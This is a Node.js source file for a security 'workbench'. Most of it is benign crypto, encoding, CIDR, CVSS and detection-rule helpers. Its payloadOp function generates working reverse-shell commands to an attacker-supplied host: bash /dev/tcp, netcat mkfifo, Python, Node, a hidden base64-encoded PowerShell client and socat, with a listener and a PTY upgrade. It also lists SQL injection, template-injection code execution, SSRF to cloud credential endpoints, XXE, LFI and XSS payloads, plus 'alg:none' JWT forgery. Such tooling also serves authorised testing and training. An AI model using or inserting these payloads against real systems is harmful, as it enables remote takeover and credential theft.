/**
 * Pure Node.js Cryptography, Encoding, Payload, CIDR, CVSS v3.1 & Detection Rule Workbench.
 * Zero third-party dependencies.
 */
import {
  createCipheriv,
  createDecipheriv,
  createHash,
  createHmac,
  randomBytes,
} from "node:crypto";

const MORSE_ENC = {
  A: ".-", B: "-...", C: "-.-.", D: "-..", E: ".", F: "..-.", G: "--.", H: "....",
  I: "..", J: ".---", K: "-.-", L: ".-..", M: "--", N: "-.", O: "---", P: ".--.",
  Q: "--.-", R: ".-.", S: "...", T: "-", U: "..-", V: "...-", W: ".--", X: "-..-",
  Y: "-.--", Z: "--..", "0": "-----", "1": ".----", "2": "..---", "3": "...--",
  "4": "....-", "5": ".....", "6": "-....", "7": "--...", "8": "---..", "9": "----.", " ": "/",
};
const MORSE_DEC = Object.fromEntries(Object.entries(MORSE_ENC).map(([k, v]) => [v, k]));

export function shannonEntropy(buf) {
  if (!buf || buf.length === 0) return 0;
  const counts = new Uint32Array(256);
  for (let i = 0; i < buf.length; i++) counts[buf[i]]++;
  let entropy = 0;
  const len = buf.length;
  for (let i = 0; i < 256; i++) {
    if (counts[i] === 0) continue;
    const p = counts[i] / len;
    entropy -= p * Math.log2(p);
  }
  return +entropy.toFixed(4);
}

function crc32Hex(buf) {
  let crc = 0xffffffff;
  for (let i = 0; i < buf.length; i++) {
    crc ^= buf[i];
    for (let j = 0; j < 8; j++) {
      crc = (crc >>> 1) ^ (crc & 1 ? 0xedb88320 : 0);
    }
  }
  return ((crc ^ 0xffffffff) >>> 0).toString(16).padStart(8, "0");
}

function parseBufferInput(p) {
  if (p.input_hex) {
    return Buffer.from(String(p.input_hex).replace(/\s|0x/gi, ""), "hex");
  }
  if (p.input_base64) {
    return Buffer.from(String(p.input_base64).replace(/\s/g, ""), "base64");
  }
  return Buffer.from(String(p.input ?? ""), "utf8");
}

function parseKeyBuffer(raw) {
  const s = String(raw ?? "");
  if (/^hex:/i.test(s)) return Buffer.from(s.slice(4).replace(/\s/g, ""), "hex");
  if (/^b64:/i.test(s)) return Buffer.from(s.slice(4).replace(/\s/g, ""), "base64");
  if (/^([0-9a-fA-F]{2})+$/.test(s) && [16, 32, 48, 64].includes(s.length)) {
    return Buffer.from(s, "hex");
  }
  return Buffer.from(s, "utf8");
}

function rc4Transform(keyBuf, dataBuf) {
  if (!keyBuf.length) throw new Error("empty RC4 key");
  const S = new Uint8Array(256);
  for (let i = 0; i < 256; i++) S[i] = i;
  let j = 0;
  for (let i = 0; i < 256; i++) {
    j = (j + S[i] + keyBuf[i % keyBuf.length]) & 0xff;
    const tmp = S[i]; S[i] = S[j]; S[j] = tmp;
  }
  const out = Buffer.alloc(dataBuf.length);
  let i = 0;
  j = 0;
  for (let k = 0; k < dataBuf.length; k++) {
    i = (i + 1) & 0xff;
    j = (j + S[i]) & 0xff;
    const tmp = S[i]; S[i] = S[j]; S[j] = tmp;
    out[k] = dataBuf[k] ^ S[(S[i] + S[j]) & 0xff];
  }
  return out;
}

export function cryptoOp(op, p = {}) {
  const input = String(p.input ?? "");
  switch (op) {
    case "encode":
    case "decode": {
      const enc = String(p.encoding || "base64").toLowerCase();
      if (op === "encode") {
        const buf = parseBufferInput(p);
        if (enc === "base64") return buf.toString("base64");
        if (enc === "base64url") return buf.toString("base64url");
        if (enc === "hex") return buf.toString("hex");
        if (enc === "url") return encodeURIComponent(input);
        if (enc === "url_all") return [...buf].map((b) => `%${b.toString(16).padStart(2, "0")}`).join("");
        if (enc === "html") return [...input].map((c) => `&#x${c.codePointAt(0).toString(16)};`).join("");
        if (enc === "unicode") return [...input].map((c) => `\\u${c.charCodeAt(0).toString(16).padStart(4, "0")}`).join("");
        if (enc === "binary") return [...buf].map((b) => b.toString(2).padStart(8, "0")).join(" ");
        if (enc === "decimal") return [...buf].map((b) => b.toString(10)).join(" ");
        if (enc === "rot13") return cryptoOp("rot", { input, amount: 13 });
        if (enc === "atbash") {
          return input.replace(/[a-zA-Z]/g, (c) =>
            c <= "Z" ? String.fromCharCode(155 - c.charCodeAt(0)) : String.fromCharCode(219 - c.charCodeAt(0)));
        }
        if (enc === "morse") {
          return input.toUpperCase().split("").map((c) => MORSE_ENC[c] ?? c).join(" ");
        }
        throw new Error(`unknown encoding: ${enc}`);
      }
      if (enc === "base64" || enc === "base64url") {
        return Buffer.from(input.replace(/\s/g, ""), enc === "base64" ? "base64" : "base64url").toString("utf8");
      }
      if (enc === "hex") return Buffer.from(input.replace(/\s|0x/gi, ""), "hex").toString("utf8");
      if (enc === "url" || enc === "url_all") return decodeURIComponent(input);
      if (enc === "html") {
        return input
          .replace(/&#x([0-9a-fA-F]+);?/g, (_, h) => String.fromCodePoint(parseInt(h, 16)))
          .replace(/&#(\d+);?/g, (_, d) => String.fromCodePoint(parseInt(d, 10)));
      }
      if (enc === "unicode") {
        return input.replace(/\\u([0-9a-fA-F]{4})/g, (_, h) => String.fromCharCode(parseInt(h, 16)));
      }
      if (enc === "binary") return Buffer.from(input.trim().split(/\s+/).map((b) => parseInt(b, 2))).toString("utf8");
      if (enc === "decimal") return Buffer.from(input.trim().split(/\s+/).map((b) => parseInt(b, 10))).toString("utf8");
      if (enc === "rot13") return cryptoOp("rot", { input, amount: 13 });
      if (enc === "atbash") return cryptoOp("encode", { input, encoding: "atbash" });
      if (enc === "morse") return input.trim().split(/\s+/).map((t) => MORSE_DEC[t] ?? t).join("");
      throw new Error(`unknown encoding: ${enc}`);
    }
    case "hash": {
      const buf = parseBufferInput(p);
      const rawAlgo = String(p.algorithm || "sha256").toLowerCase();
      if (rawAlgo === "crc32") return crc32Hex(buf);
      const digest = (a) => createHash(a).update(buf).digest("hex");
      if (rawAlgo === "all") {
        return {
          crc32: crc32Hex(buf),
          md5: digest("md5"),
          sha1: digest("sha1"),
          sha224: digest("sha224"),
          sha256: digest("sha256"),
          sha384: digest("sha384"),
          sha512: digest("sha512"),
          "sha3-256": digest("sha3-256"),
        };
      }
      const normalized = rawAlgo.startsWith("sha3") ? rawAlgo : rawAlgo.replace(/-/g, "");
      return digest(normalized);
    }
    case "hmac": {
      const algo = String(p.algorithm || "sha256").toLowerCase().replace(/^hmac-?/, "");
      const key = parseKeyBuffer(p.key);
      const buf = parseBufferInput(p);
      const mac = createHmac(algo, key).update(buf);
      return { hex: mac.digest("hex"), base64: createHmac(algo, key).update(buf).digest("base64") };
    }
    case "aes_encrypt":
    case "aes_decrypt": {
      const key = parseKeyBuffer(p.key);
      if (![16, 24, 32].includes(key.length)) {
        throw new Error(`AES key must be 16/24/32 bytes (got ${key.length})`);
      }
      const mode = String(p.mode || "cbc").toLowerCase();
      const bits = key.length * 8;
      if (mode === "gcm") {
        const iv = p.iv ? parseKeyBuffer(p.iv) : randomBytes(12);
        if (op === "aes_encrypt") {
          const cipher = createCipheriv(`aes-${bits}-gcm`, key, iv);
          const ct = Buffer.concat([cipher.update(parseBufferInput(p)), cipher.final()]);
          const tag = cipher.getAuthTag();
          return { iv_hex: iv.toString("hex"), ciphertext_hex: ct.toString("hex"), tag_hex: tag.toString("hex"), combined_base64: Buffer.concat([iv, ct, tag]).toString("base64") };
        }
        const cipherData = parseBufferInput(p);
        const tag = p.tag ? parseKeyBuffer(p.tag) : cipherData.subarray(cipherData.length - 16);
        const body = p.tag ? cipherData : cipherData.subarray(0, cipherData.length - 16);
        const decipher = createDecipheriv(`aes-${bits}-gcm`, key, iv);
        decipher.setAuthTag(tag);
        const pt = Buffer.concat([decipher.update(body), decipher.final()]);
        return { utf8: pt.toString("utf8"), hex: pt.toString("hex") };
      }
      const iv = mode === "ecb" ? Buffer.alloc(0) : (p.iv ? parseKeyBuffer(p.iv) : Buffer.alloc(16, 0));
      const alg = `aes-${bits}-${mode}`;
      if (op === "aes_encrypt") {
        const cipher = createCipheriv(alg, key, iv);
        const ct = Buffer.concat([cipher.update(parseBufferInput(p)), cipher.final()]);
        return { iv_hex: iv.toString("hex"), ciphertext_hex: ct.toString("hex"), ciphertext_base64: ct.toString("base64") };
      }
      const decipher = createDecipheriv(alg, key, iv);
      const pt = Buffer.concat([decipher.update(parseBufferInput(p)), decipher.final()]);
      return { utf8: pt.toString("utf8"), hex: pt.toString("hex") };
    }
    case "rc4": {
      const out = rc4Transform(parseKeyBuffer(p.key), parseBufferInput(p));
      return { hex: out.toString("hex"), base64: out.toString("base64"), utf8: out.toString("utf8") };
    }
    case "xor": {
      const key = parseKeyBuffer(p.key);
      if (!key.length) throw new Error("empty xor key");
      const data = parseBufferInput(p);
      const out = Buffer.alloc(data.length);
      for (let i = 0; i < data.length; i++) out[i] = data[i] ^ key[i % key.length];
      return { hex: out.toString("hex"), base64: out.toString("base64"), text: out.toString("utf8") };
    }
    case "xor_brute": {
      const data = parseBufferInput(p);
      const ETAOIN = " etaoinshrdluETAOINSHRDLU{}_-0123456789";
      const results = [];
      for (let k = 0; k < 256; k++) {
        const out = Buffer.alloc(data.length);
        for (let i = 0; i < data.length; i++) out[i] = data[i] ^ k;
        const s = out.toString("utf8");
        const printable = [...s].filter((c) => c >= " " && c <= "~").length / Math.max(1, s.length);
        if (printable > 0.82) {
          const common = [...s].filter((c) => ETAOIN.includes(c)).length / Math.max(1, s.length);
          const score = printable * 0.4 + common * 0.6;
          results.push({
            key: k,
            key_hex: k.toString(16).padStart(2, "0"),
            key_ascii: k >= 32 && k < 127 ? String.fromCharCode(k) : null,
            score: +score.toFixed(3),
            text: s.slice(0, 200),
          });
        }
      }
      return results.sort((a, b) => b.score - a.score).slice(0, 20);
    }
    case "rot": {
      const n = ((parseInt(p.amount ?? "13", 10) % 26) + 26) % 26;
      return input.replace(/[a-zA-Z]/g, (c) => {
        const b = c <= "Z" ? 65 : 97;
        return String.fromCharCode(((c.charCodeAt(0) - b + n) % 26) + b);
      });
    }
    case "caesar_brute": {
      const rows = [];
      for (let n = 1; n < 26; n++) {
        rows.push({ shift: n, text: cryptoOp("rot", { input, amount: n }).slice(0, 140) });
      }
      return rows;
    }
    case "freq":
    case "entropy": {
      const buf = parseBufferInput(p);
      const total = input.length || 1;
      const freq = {};
      for (const c of input.toLowerCase()) if (/[a-z]/.test(c)) freq[c] = (freq[c] || 0) + 1;
      const sorted = Object.entries(freq)
        .sort((a, b) => b[1] - a[1])
        .map(([c, n]) => ({ char: c, count: n, pct: +((n / total) * 100).toFixed(2) }));
      let ic = 0;
      for (const [, n] of Object.entries(freq)) ic += n * (n - 1);
      const letters = Object.values(freq).reduce((a, b) => a + b, 0);
      const indexOfCoincidence = letters > 1 ? +(ic / (letters * (letters - 1))).toFixed(4) : 0;
      return {
        byte_length: buf.length,
        shannon_entropy: shannonEntropy(buf),
        total_chars: input.length,
        letter_count: letters,
        index_of_coincidence: indexOfCoincidence,
        top: sorted.slice(0, 15),
      };
    }
    case "jwt_decode": {
      const parts = input.trim().replace(/^Bearer\s+/i, "").split(".");
      if (parts.length < 2) throw new Error("not a JWT");
      const dec = (s) => JSON.parse(Buffer.from(s, "base64url").toString("utf8"));
      return {
        header: dec(parts[0]),
        payload: dec(parts[1]),
        signature_hex: parts[2] ? Buffer.from(parts[2], "base64url").toString("hex") : "",
      };
    }
    case "jwt_forge": {
      const alg = String(p.algorithm || "HS256").toUpperCase();
      const payloadObj = typeof p.payload === "object" && p.payload
        ? p.payload
        : JSON.parse(input || "{}");
      const header = { alg: alg === "NONE" ? "none" : alg, typ: "JWT", ...(p.header || {}) };
      const seg1 = Buffer.from(JSON.stringify(header)).toString("base64url");
      const seg2 = Buffer.from(JSON.stringify(payloadObj)).toString("base64url");
      if (alg === "NONE") return { token: `${seg1}.${seg2}.` };
      const digestAlg = alg === "HS384" ? "sha384" : alg === "HS512" ? "sha512" : "sha256";
      const sig = createHmac(digestAlg, parseKeyBuffer(p.key)).update(`${seg1}.${seg2}`).digest("base64url");
      return { token: `${seg1}.${seg2}.${sig}` };
    }
    case "identify_hash": {
      const h = input.trim();
      const cands = [];
      if (/^[0-9a-fA-F]{8}$/.test(h)) cands.push("crc32", "adler32");
      if (/^[0-9a-fA-F]{32}$/.test(h)) cands.push("md5", "ntlm", "md4");
      if (/^[0-9a-fA-F]{40}$/.test(h)) cands.push("sha1", "ripemd160", "mysql5");
      if (/^[0-9a-fA-F]{56}$/.test(h)) cands.push("sha224", "sha3-224");
      if (/^[0-9a-fA-F]{64}$/.test(h)) cands.push("sha256", "sha3-256", "blake2s", "sm3");
      if (/^[0-9a-fA-F]{96}$/.test(h)) cands.push("sha384", "sha3-384");
      if (/^[0-9a-fA-F]{128}$/.test(h)) cands.push("sha512", "sha3-512", "blake2b", "whirlpool");
      if (/^\$2[aby]\$/.test(h)) cands.push("bcrypt (hashcat 3200)");
      if (h.startsWith("$6$")) cands.push("sha512crypt (hashcat 1800)");
      if (h.startsWith("$5$")) cands.push("sha256crypt (hashcat 7400)");
      if (h.startsWith("$1$")) cands.push("md5crypt (hashcat 500)");
      if (h.startsWith("$argon2")) cands.push("argon2");
      if (h.startsWith("$y$")) cands.push("yescrypt");
      if (/^\$krb5tgs\$/.test(h)) cands.push("Kerberoast TGS-REP (hashcat 13100)");
      if (/^\$krb5asrep\$/.test(h)) cands.push("AS-REP Roasting (hashcat 18200)");
      if (/^[^:]+:[0-9]+:[a-fA-F0-9]{32}:[a-fA-F0-9]{32}:::$/.test(h)) cands.push("SAM/NTLM dump (hashcat 1000)");
      return { input_len: h.length, candidates: cands.length ? cands : ["unknown — verify context"] };
    }
    case "int_convert": {
      const v = input.trim();
      let n;
      if (/^0x[0-9a-f]+$/i.test(v)) n = BigInt(v);
      else if (/^0b[01]+$/i.test(v)) n = BigInt(v);
      else if (/^-?\d+$/.test(v)) n = BigInt(v);
      else throw new Error("not an integer");
      const hex = (n < 0n ? -n : n).toString(16);
      const bytes = Buffer.from(hex.length % 2 ? `0${hex}` : hex, "hex");
      return {
        dec: n.toString(10),
        hex: `0x${hex}`,
        bytes_le_hex: Buffer.from(bytes).reverse().toString("hex"),
        bytes_be_hex: bytes.toString("hex"),
        u32_le: `0x${Buffer.from(bytes.subarray(-4)).reverse().toString("hex").padStart(8, "0")}`,
        u64_le: `0x${Buffer.from(bytes.subarray(-8)).reverse().toString("hex").padStart(16, "0")}`,
        ascii: [...bytes].map((b) => (b >= 32 && b < 127 ? String.fromCharCode(b) : ".")).join(""),
      };
    }
    default:
      throw new Error(`unknown crypto op: ${op}`);
  }
}

function ipToInt(ip) {
  const parts = ip.trim().split(".").map((x) => Number(x));
  if (parts.length !== 4 || parts.some((n) => !Number.isInteger(n) || n < 0 || n > 255)) {
    throw new Error(`invalid IPv4: ${ip}`);
  }
  return (((parts[0] << 24) | (parts[1] << 16) | (parts[2] << 8) | parts[3]) >>> 0);
}

function intToIp(n) {
  return [(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255].join(".");
}

export function calculateCvssV31(vectorStr) {
  const raw = String(vectorStr || "").trim().replace(/^CVSS:3\.[01]\//i, "");
  const m = Object.fromEntries(raw.split("/").map((kv) => kv.split(":").map((s) => s.trim().toUpperCase())));
  const AV = { N: 0.85, A: 0.62, L: 0.55, P: 0.2 }[m.AV];
  const AC = { L: 0.77, H: 0.44 }[m.AC];
  const S = m.S;
  const PR = S === "C" ? { N: 0.85, L: 0.68, H: 0.5 }[m.PR] : { N: 0.85, L: 0.62, H: 0.27 }[m.PR];
  const UI = { N: 0.85, R: 0.62 }[m.UI];
  const CIA = { N: 0, L: 0.22, H: 0.56 };
  const c = CIA[m.C], i = CIA[m.I], a = CIA[m.A];
  if ([AV, AC, PR, UI, c, i, a].some((v) => v === undefined) || !["U", "C"].includes(S)) {
    throw new Error("Invalid CVSS v3.1 vector (expected AV/AC/PR/UI/S/C/I/A)");
  }
  const iss = 1 - (1 - c) * (1 - i) * (1 - a);
  const impact = S === "U" ? 6.42 * iss : 7.52 * (iss - 0.029) - 3.25 * Math.pow(iss - 0.02, 15);
  const exploitability = 8.22 * AV * AC * PR * UI;
  const roundup = (val) => {
    const intInput = Math.round(val * 100000);
    return intInput % 10000 === 0 ? intInput / 100000 : (Math.floor(intInput / 10000) + 1) / 10;
  };
  const baseScore = impact <= 0
    ? 0
    : S === "U"
      ? roundup(Math.min(impact + exploitability, 10))
      : roundup(Math.min(1.08 * (impact + exploitability), 10));
  const severity = baseScore === 0 ? "None" : baseScore < 4.0 ? "Low" : baseScore < 7.0 ? "Medium" : baseScore < 9.0 ? "High" : "Critical";
  return {
    vector: `CVSS:3.1/AV:${m.AV}/AC:${m.AC}/PR:${m.PR}/UI:${m.UI}/S:${S}/C:${m.C}/I:${m.I}/A:${m.A}`,
    baseScore,
    severity,
    impactSubscore: +Math.max(0, impact).toFixed(2),
    exploitabilitySubscore: +exploitability.toFixed(2),
  };
}

export function payloadOp(op, p = {}) {
  switch (op) {
    case "revshell": {
      const host = String(p.lhost || "10.10.14.1");
      const port = Number(p.lport || 4444);
      const psRaw = `$c=New-Object Net.Sockets.TCPClient('${host}',${port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$w=[text.encoding]::ASCII.GetBytes($r+'PS '+(pwd).Path+'> ');$s.Write($w,0,$w.Length);$s.Flush()};$c.Close()`;
      const connectors = {
        bash_tcp: `bash -c 'bash -i >& /dev/tcp/${host}/${port} 0>&1'`,
        nc_mkfifo: `rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${host} ${port} >/tmp/f`,
        python3: `python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("${host}",${port}));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/sh")'`,
        nodejs: `node -e 'const s=require("net").connect(${port},"${host}",()=>{const sh=require("child_process").spawn("/bin/sh",["-i"]);s.pipe(sh.stdin);sh.stdout.pipe(s);sh.stderr.pipe(s)})'`,
        powershell_b64: `powershell -NoP -NonI -W Hidden -Enc ${Buffer.from(psRaw, "utf16le").toString("base64")}`,
        socat_pty: `socat TCP:${host}:${port} EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane`,
      };
      const variant = p.variant && connectors[p.variant] ? { [p.variant]: connectors[p.variant] } : connectors;
      return {
        lhost: host,
        lport: port,
        listener: `nc -lvnp ${port}`,
        pty_upgrade: "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'; export TERM=xterm; stty raw -echo; fg",
        connectors: variant,
      };
    }
    case "web_vectors": {
      const cat = String(p.category || "ssti").toLowerCase();
      const vectors = {
        sqli: [
          "' OR '1'='1'-- -",
          "\" OR \"1\"=\"1\"-- -",
          "1' AND (SELECT 1 FROM (SELECT(SLEEP(3)))a)-- -",
          "1' UNION SELECT NULL,version(),current_user-- -",
        ],
        ssti: [
          "{{7*7}} / ${{7*7}} / <%= 7*7 %> / #{7*7}",
          "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
          "${T(java.lang.Runtime).getRuntime().exec('id')}",
          "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
        ],
        ssrf: [
          "http://127.0.0.1:80/",
          "http://2130706433/",
          "http://[::ffff:127.0.0.1]/",
          "http://169.254.169.254/latest/meta-data/",
          "http://100.100.100.200/latest/meta-data/ram/security-credentials/",
        ],
        xxe: [
          "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY xxe SYSTEM \"file:///etc/hostname\">]><r>&xxe;</r>",
        ],
        lfi: [
          "../../../../etc/passwd",
          "..%2f..%2f..%2f..%2fetc%2fpasswd",
          "php://filter/convert.base64-encode/resource=index.php",
        ],
        xss: [
          "\"><svg/onload=confirm(document.domain)>",
          "javascript:confirm(document.domain)//",
        ],
      };
      return { category: cat, vectors: vectors[cat] || vectors };
    }
    case "cidr": {
      const raw = String(p.cidr || "192.168.1.0/24").trim();
      const [ipStr, prefixStr = "32"] = raw.split("/");
      const prefix = Number(prefixStr);
      if (!Number.isInteger(prefix) || prefix < 0 || prefix > 32) throw new Error("invalid CIDR prefix");
      const ip = ipToInt(ipStr);
      const mask = prefix === 0 ? 0 : ((0xffffffff << (32 - prefix)) >>> 0);
      const net = (ip & mask) >>> 0;
      const bcast = (net | (~mask >>> 0)) >>> 0;
      const total = Math.pow(2, 32 - prefix);
      const first = prefix >= 31 ? net : (net + 1) >>> 0;
      const last = prefix >= 31 ? bcast : (bcast - 1) >>> 0;
      const sample = [];
      for (let cur = first; cur <= last && sample.length < 32; cur++) sample.push(intToIp(cur));
      return {
        cidr: `${intToIp(net)}/${prefix}`,
        netmask: intToIp(mask),
        network: intToIp(net),
        broadcast: intToIp(bcast),
        firstHost: intToIp(first),
        lastHost: intToIp(last),
        totalAddresses: total,
        sampleHosts: sample,
      };
    }
    case "cvss":
      return calculateCvssV31(p.vector);
    case "detection_rule": {
      const format = String(p.format || "yara").toLowerCase();
      const name = String(p.name || "zkali_detection").replace(/[^a-zA-Z0-9_]/g, "_");
      const indicators = Array.isArray(p.indicators) && p.indicators.length ? p.indicators : ["suspicious_marker"];
      if (format === "yara") {
        const strs = indicators.map((s, idx) => `    $s${idx} = ${JSON.stringify(String(s))} ascii wide`).join("\n");
        return {
          format: "yara",
          rule: `rule ${name} {\n  meta:\n    author = "zkali-blue"\n    date = "${new Date().toISOString().slice(0, 10)}"\n  strings:\n${strs}\n  condition:\n    any of ($s*)\n}`,
        };
      }
      if (format === "sigma") {
        const items = indicators.map((s) => `      - '${String(s).replace(/'/g, "''")}'`).join("\n");
        return {
          format: "sigma",
          rule: `title: ${name}\nstatus: experimental\nauthor: zkali-blue\ndate: ${new Date().toISOString().slice(0, 10)}\nlogsource:\n  category: process_creation\ndetection:\n  selection:\n    CommandLine|contains:\n${items}\n  condition: selection\nlevel: high`,
        };
      }
      const first = String(indicators[0]).replace(/"/g, "\\\"");
      return {
        format: "suricata",
        rule: `alert http any any -> any any (msg:"ZKALI ${name}"; content:"${first}"; classtype:trojan-activity; sid:9000001; rev:1;)`,
      };
    }
    default:
      throw new Error(`unknown payload op: ${op}`);
  }
}
